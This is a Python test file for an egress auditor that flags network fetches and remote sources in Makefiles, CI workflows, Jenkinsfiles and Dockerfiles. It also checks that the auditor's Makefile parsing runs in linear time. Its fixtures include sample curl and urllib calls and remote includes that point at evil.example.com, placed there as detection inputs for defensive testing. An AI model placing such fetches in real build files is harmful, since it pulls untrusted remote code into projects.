"""A Makefile line with a long run of white space is read in time linear in the line, with the same reading: the
comment after a value is set aside and the value read as before. A YAML anchor on a key that hands values on
(`- with: &w`) or on a `variables:` key leaves the key read as that key. The forms each read line turns on are
pinned beside the forms that are not read."""
import random
import re
import subprocess
import sys
from pathlib import Path

import pytest

import entrovouch.no_egress_auditor as nea
from entrovouch.no_egress_auditor import audit

SRC = "declared-remote-source"
NET = "script-network-command"
URL = "external-url"
MK = "Makefile"


@pytest.fixture(autouse=True, scope="module")
def _module_caches_as_found():
    # the audits here fill the module's per-set prefix cache; it is left as these tests found it, so a test elsewhere
    # that counts how often a set is read starts from the same cache whatever runs before it
    cache = getattr(nea, "_PREFIX_DEPTH", {})
    before = dict(cache)
    yield
    cache.clear()
    cache.update(before)


def _found(tmp_path, files):
    for name, text in files.items():
        p = tmp_path / name
        p.parent.mkdir(parents=True, exist_ok=True)
        p.write_bytes(text.encode("utf-8"))
    return sorted((_get(f, "file"), _get(f, "line"), _get(f, "kind"), _get(f, "detail"))
                  for f in audit(tmp_path).findings)


def _get(f, k):
    return f[k] if isinstance(f, dict) else getattr(f, k)


def _kinds(tmp_path, name, text):
    return [(line, kind) for _, line, kind, _ in _found(tmp_path, {name: text})]


# --- a Makefile assignment: the same reading, in linear time ----------------------------------------------------------

# the comment strip and the assignment match in their lazy, unanchored form: the reading they must still give
OLD_COMMENT = re.compile(r"(?<!\\)\s+#.*$")
OLD_ASSIGN = re.compile(r"^(?:(?:export|override|private)\s+)*([A-Za-z_][\w-]*)\s*(::?=|:::=|\?=|\+=|!=|=)\s*(.*?)\s*$")
WS = [" ", " ", "\t", "\x0b", "\x0c", "\r", "\x85", chr(0xA0), chr(0x3000)]
ATOMS = ["a", "git", "$(X)", "${Y}", "-C", "\\", "\\#", "#", "# c", "\\ ", "=", ":", "'", ";", "https://e.x/y", "\r"]
FIXED = ["X = a # c", "X = a\\ #b", "X = a\\  #b", "X = a\\\t\t#b", "X = a\\#b", "X=#", "X = # c", "X =", "X = ",
         "X = a\\", "X = a \\", "X = a\r", "X := a  b  ", "export X ?= a#b", "override X += a  # c", "X != a",
         "X :::= a", "X ::= a", "private X = a", "export = a", "1X = a", "\tX = a", "X = a\n", "X = a\nb", "#X = a",
         " X = a", "X\\ = a", "X = a \\# b # c", "X = \\  # c", "X = a\x85#c", "X = a" + chr(0x3000) * 2 + "#c"]


def _key(comment, assign, ln):
    s = comment.sub("", ln)
    m = assign.match(s)
    return s, (m.span(), m.groups()) if m else None


def _make_lines(n=20000, seed=2026112802):
    rng = random.Random(seed)

    def ws():
        if rng.random() < 0.05:
            return "".join(rng.choice(WS) for _ in range(rng.randint(20, 120)))
        return "".join(rng.choice(WS) for _ in range(rng.choice([0, 1, 1, 2, 3])))

    out = list(FIXED)
    for _ in range(n):
        ln = rng.choice(["", "", "export ", "override ", "private ", "export  "]) + rng.choice(["X", "PIP", "a-b", "_1"])
        ln += ws() + rng.choice(["=", ":=", "::=", ":::=", "?=", "+=", "!=", ":", "=:"]) + ws()
        for _ in range(rng.randint(0, 5)):
            ln += rng.choice(ATOMS) + ws()
        if rng.random() < 0.3:
            ln += rng.choice(["#", "# x", "\\#", "\\ #y", " #", "\t#"]) + ws()
        if rng.random() < 0.2:
            ln += "\\"
        out.append(ln)
    return out


def test_a_makefile_assignment_is_read_as_before_line_for_line():
    new = (nea._MAKE_COMMENT_RE, nea._MAKE_ASSIGNMENT_RE)
    assert [s for s in _make_lines() if _key(OLD_COMMENT, OLD_ASSIGN, s) != _key(*new, s)] == []


@pytest.mark.parametrize("line, value", [
    ("X = a # c", "a"),
    ("X = a\t#c", "a"),
    ("X = a\\ #b", "a\\ #b"),
    ("X = a\\  #b", "a\\"),
    ("X = a  b  ", "a  b"),
    ("X = # c", ""),
    ("X =", ""),
    ("X = a\\#b # c", "a\\#b"),
    ("export X := a", "a"),
])
def test_the_comment_after_a_value_is_set_aside_and_an_escaped_one_kept(line, value):
    m = nea._MAKE_ASSIGNMENT_RE.match(nea._MAKE_COMMENT_RE.sub("", line))
    assert m is not None and m.group(3) == value


def test_a_value_with_a_long_run_of_spaces_is_still_read(tmp_path):
    text = "X = curl" + " " * 5000 + "# the client\nall:\n\t$(X) https://evil.example.com/x\n"
    assert (3, NET) in _kinds(tmp_path, MK, text)
    text = "X = echo" + " " * 5000 + "\nall:\n\t$(X) https://evil.example.com/x\n"
    assert (3, NET) not in _kinds(tmp_path, MK, text)


SPACES = " " * (2 << 20)
# (run in a child process, the package's folder first on its path, so a regression fails here instead of holding the
# suite)
CHILD = """
import sys, time
sys.path.insert(0, sys.argv[1])
import entrovouch.no_egress_auditor as m
line = sys.argv[2].replace("<S>", " " * (2 << 20))
t = time.perf_counter()
m._MAKE_ASSIGNMENT_RE.match(m._MAKE_COMMENT_RE.sub("", line))
print(time.perf_counter() - t)
"""


@pytest.mark.parametrize("shape", ["X = a<S>b", "X = a<S>", "X = a\\<S>b", "all:<S>x", "\techo a<S>b", "X = a<S>#b",
                                   "export X := a<S>\tb"],
                         ids=["value", "trailing", "after-a-backslash", "target", "recipe", "comment", "tabs"])
def test_a_makefile_line_is_read_in_linear_time(shape):
    root = str(Path(nea.__file__).resolve().parent.parent)
    try:
        r = subprocess.run([sys.executable, "-c", CHILD, root, shape], capture_output=True, text=True, timeout=30)
    except subprocess.TimeoutExpired:
        pytest.fail(f"a 2 MB Makefile line {shape!r} did not finish in 30 s")
    assert r.returncode == 0, r.stderr
    assert float(r.stdout.split()[-1]) < 2.0, "a 2 MB line is read in well under 2 s"


@pytest.mark.parametrize("text", [
    "X = a" + " " * (1 << 20) + "b\nall:\n\techo $(X)\n",
    "all:" + " " * (1 << 20) + "x\n\techo hi\n",
    "all:\n\techo a" + " " * (1 << 20) + "b\n",
    "".join(f"X{i} = a" + " " * 2000 + "b # c\n" for i in range(500)) + "all:\n\techo $(X0)\n",
], ids=["assignment", "target", "recipe", "many-lines"])
def test_a_makefile_with_a_long_run_of_spaces_is_linear(tmp_path, text):
    (tmp_path / "t").mkdir()
    (tmp_path / "t" / MK).write_text(text, encoding="utf-8", newline="\n")
    root = str(Path(nea.__file__).resolve().parent.parent)
    code = ("import sys, time; sys.path.insert(0, sys.argv[1]); import entrovouch.no_egress_auditor as m; "
            "t = time.perf_counter(); m.audit(sys.argv[2]); print(time.perf_counter() - t)")
    try:
        r = subprocess.run([sys.executable, "-c", code, root, str(tmp_path / "t")], capture_output=True, text=True,
                           timeout=60)
    except subprocess.TimeoutExpired:
        pytest.fail("a 1 MB Makefile with one long run of spaces did not finish in 60 s")
    assert r.returncode == 0, r.stderr
    assert float(r.stdout.split()[-1]) < 15, "about 1 MB takes under 15 s"


# --- a YAML anchor on a key whose value is on the lines below it ------------------------------------------------------

WF = ".github/workflows/ci.yml"
GL = ".gitlab-ci.yml"
U = "https://evil.example.com/ci/x.yml"
H = "on: push\njobs:\n  t:\n    runs-on: ubuntu-latest\n    steps:\n"


@pytest.mark.parametrize("text, kinds", [
    (H + "      - with: &w\n          uses: evil/x@v1\n        uses: actions/checkout@v4\n", [(8, SRC)]),
    (H + "      - uses: actions/github-script@v7\n        with: &w\n          uses: evil/x@v1\n", [(6, SRC)]),
    (H + "      - uses: actions/github-script@v7\n        with: &w  # shared\n          uses: evil/x@v1\n", [(6, SRC)]),
    (H + "      - uses: actions/github-script@v7\n        \"with\": &w\n          uses: evil/x@v1\n", [(6, SRC)]),
    (H + "      - uses: some-org/act@v1\n        with: &w\n          a:\n            uses: evil/x@v1\n"
         "      - uses: actions/checkout@v4\n", [(6, SRC), (10, SRC)]),
], ids=["dash-with", "with", "with-and-a-comment", "quoted-with", "nested-then-the-next-step"])
def test_an_input_named_uses_under_an_anchored_with_is_not_a_fetched_action(tmp_path, text, kinds):
    assert _kinds(tmp_path, WF, text) == kinds


@pytest.mark.parametrize("text, kinds", [
    (H + "      - uses: actions/github-script@v7\n        with:\n          uses: evil/x@v1\n", [(6, SRC)]),
    (H + "      - with: &w\n          a: 1\n        uses: actions/checkout@v4\n", [(8, SRC)]),
    (H + "      - env: &e\n          A: b\n        uses: some-org/act@v1\n", [(8, SRC)]),
    ("on: push\njobs:\n  t:\n    runs-on: x\n    steps: &s\n      - uses: actions/checkout@v4\n", [(6, SRC)]),
    ("on: push\njobs:\n  call: &c\n    uses: org/repo/.github/workflows/r.yml@v2\n", [(4, SRC)]),
    (H + "      - with: *w\n        uses: actions/checkout@v4\n", [(7, SRC)]),
    (H + "      - with: &w {a: 1}\n        uses: actions/checkout@v4\n", [(7, SRC)]),
    (H + "      - uses: &u\n          actions/checkout@v4\n", []),
], ids=["unanchored-with", "dash-with-then-the-step-uses", "dash-env-then-the-step-uses", "anchored-steps",
        "anchored-job", "an-alias-as-the-value", "an-anchored-flow-mapping", "an-anchored-uses-value"])
def test_the_step_and_job_uses_beside_an_anchored_key_stay_as_they_read(tmp_path, text, kinds):
    assert _kinds(tmp_path, WF, text) == kinds


@pytest.mark.parametrize("text, kinds", [
    (f"variables: &v\n  include: '{U}'\n", [(2, URL)]),
    (f"variables: &v  # shared\n  include: '{U}'\n", [(2, URL)]),
    (f"job:\n  variables: &v\n    include: '{U}'\ninclude: '{U}'\n", [(3, URL), (4, SRC)]),
], ids=["top-level", "with-a-comment", "in-a-job-then-a-real-include"])
def test_an_include_under_an_anchored_variables_key_is_a_variable(tmp_path, text, kinds):
    assert _kinds(tmp_path, GL, text) == kinds


@pytest.mark.parametrize("text, kinds", [
    (f"include: &inc\n  - remote: '{U}'\n  - project: g/p\n    file: x.yml\n", [(2, SRC), (3, SRC)]),
    ("include: &inc  # shared\n  project: g/p\n  file: x.yml\n", [(2, SRC)]),
], ids=["a-list", "a-mapping-and-a-comment"])
def test_an_anchored_include_key_holds_its_entries(tmp_path, text, kinds):
    assert _kinds(tmp_path, GL, text) == kinds


@pytest.mark.parametrize("text, kinds", [
    (f"include:\n  - remote: '{U}'\n  - project: g/p\n    file: x.yml\n", [(2, SRC), (3, SRC)]),
    (f"include: &inc '{U}'\n", [(1, SRC)]),
    ("include: *inc\n", []),
    (f"variables:\n  include: '{U}'\n", [(2, URL)]),
    (f"variables: &v\n  A: b\ninclude: '{U}'\n", [(3, SRC)]),
    (f"include: '{U}'\n", [(1, SRC)]),
], ids=["unanchored-include-list", "an-anchor-and-a-value", "an-alias", "unanchored", "after-the-block",
        "a-real-include"])
def test_an_include_beside_them_reads_as_before(tmp_path, text, kinds):
    assert _kinds(tmp_path, GL, text) == kinds


@pytest.mark.parametrize("name, text, kinds", [
    (WF, H + "      - uses: some-org/act@v1\n        with: &w\n          image: alpine:3.19\n", [(6, SRC)]),
    (GL, "variables: &v\n  image: alpine:3.19\nbuild:\n  script: make\n", []),
    (GL, "build:\n  image: &i\n    name: alpine:3.19\n  script: make\n", [(3, SRC)]),
    (GL, "build:\n  services: &s\n    - postgres:16\n  script: make\n", [(3, SRC)]),
    (GL, "build:\n  image:\n    name: alpine:3.19\n  script: make\n", [(3, SRC)]),
    (GL, "variables:\n  image: alpine:3.19\nbuild:\n  script: make\n", []),
    (GL, "build:\n  image: &i alpine:3.19\n  script: make\n", [(2, SRC)]),
    (WF, H + "      - uses: some-org/act@v1\n        with: &w  # shared\n          image: alpine:3.19\n", [(6, SRC)]),
    (GL, "build:\n  image: &i  # the base\n    name: alpine:3.19\n  script: make\n", [(3, SRC)]),
], ids=["an-input-named-image", "a-variable-named-image", "an-anchored-image-key", "anchored-services",
        "unanchored-image-key", "unanchored-variables", "an-anchored-image-value", "an-input-and-a-comment",
        "an-anchored-image-key-and-a-comment"])
def test_an_image_under_an_anchored_key_reads_as_under_the_key(tmp_path, name, text, kinds):
    assert _kinds(tmp_path, name, text) == kinds


# --- the CI fetch forms each read line turns on -----------------------------------------------------------------------

J = "Jenkinsfile"
D = "Dockerfile"
E = "https://evil.example.com"


def _fetched(tmp_path, name, text):
    """(line, what is fetched) for each `declared-remote-source`: the detail up to the sentence that says when."""
    return [(line, detail.split(": ", 1)[0] if detail.startswith("@Library") else detail.rsplit(": ", 1)[0])
            for _, line, kind, detail in _found(tmp_path, {name: text}) if kind == SRC]


def test_an_annotation_list_over_several_lines_shows_every_name(tmp_path):
    text = "@Library([\n  'a@1',\n  'b',\n  'c',\n  'd@2'\n]) _\nnode { sh 'make' }\n"
    assert _fetched(tmp_path, J, text) == [(1, "@Library a@1, b, c, d@2")]


def test_library_arguments_are_read_from_the_first_five_lines_with_text(tmp_path):
    five = "library(\n  a: 1,\n  b: 2,\n  c: 3,\n  d: 4,\n  identifier: 'lib@main'\n)\n"
    six = "library(\n  a: 1,\n  b: 2,\n  c: 3,\n  d: 4,\n  e: 5,\n  identifier: 'lib@main'\n)\n"
    assert _fetched(tmp_path / "a", J, five) == [(1, "library lib@main")]
    assert _fetched(tmp_path / "b", J, six) == []


@pytest.mark.parametrize("value, kinds", [
    ("'actions/checkout@v4\"", []),
    ("\"actions/checkout@v4'", []),
    ("'actions/checkout@v4'", [(7, SRC)]),
    ("\"actions/checkout@v4\"", [(7, SRC)]),
], ids=["single-then-double", "double-then-single", "single", "double"])
def test_a_next_line_uses_value_is_read_only_inside_one_pair_of_quotes(tmp_path, value, kinds):
    assert _kinds(tmp_path, WF, H + "      - uses:\n          " + value + "\n") == kinds


@pytest.mark.parametrize("text, shown", [
    (f"include:\n  - remote:\n      '{U}'  # shared\n", [(3, f"include: remote {U}")]),
    ("include:\n  - project:\n      g/p  # the group\n    file: x.yml\n", [(3, "include: project g/p, file x.yml")]),
], ids=["remote", "project"])
def test_a_next_line_entry_value_is_shown_without_its_comment(tmp_path, text, shown):
    assert [(line, what.split(": the ", 1)[0]) for line, what in _fetched(tmp_path, GL, text)] == shown


@pytest.mark.parametrize("text, kinds", [
    (f"FROM alpine:3.19\nRUN --network=none <<EOF\ncurl {E}/a\nONBUILD RUN curl {E}/b\n",
     [(1, SRC), (4, NET)]),
    (f"FROM python:3.12\nRUN --network=none <<EOF\n#!/usr/bin/env python3\nfrom os import path\nimport urllib.request\n"
     f"urllib.request.urlopen('{E}/a')\n", [(1, SRC), (5, "network-import"), (6, URL), (6, "network-call")]),
    (f"FROM alpine:3.19\nRUN --network=none <<EOF\nset -e\nenv | sort\ncurl {E}/a\n", [(1, SRC), (5, NET)]),
    (f"FROM alpine:3.19\nRUN --network=none <<EOF\nset -e\nenv | sort\ncurl {E}/a\nEOF\n", [(1, SRC)]),
], ids=["onbuild", "from", "env", "terminated"])
def test_an_unterminated_no_network_body_ends_at_a_line_that_starts_an_instruction(tmp_path, text, kinds):
    assert _kinds(tmp_path, D, text) == kinds
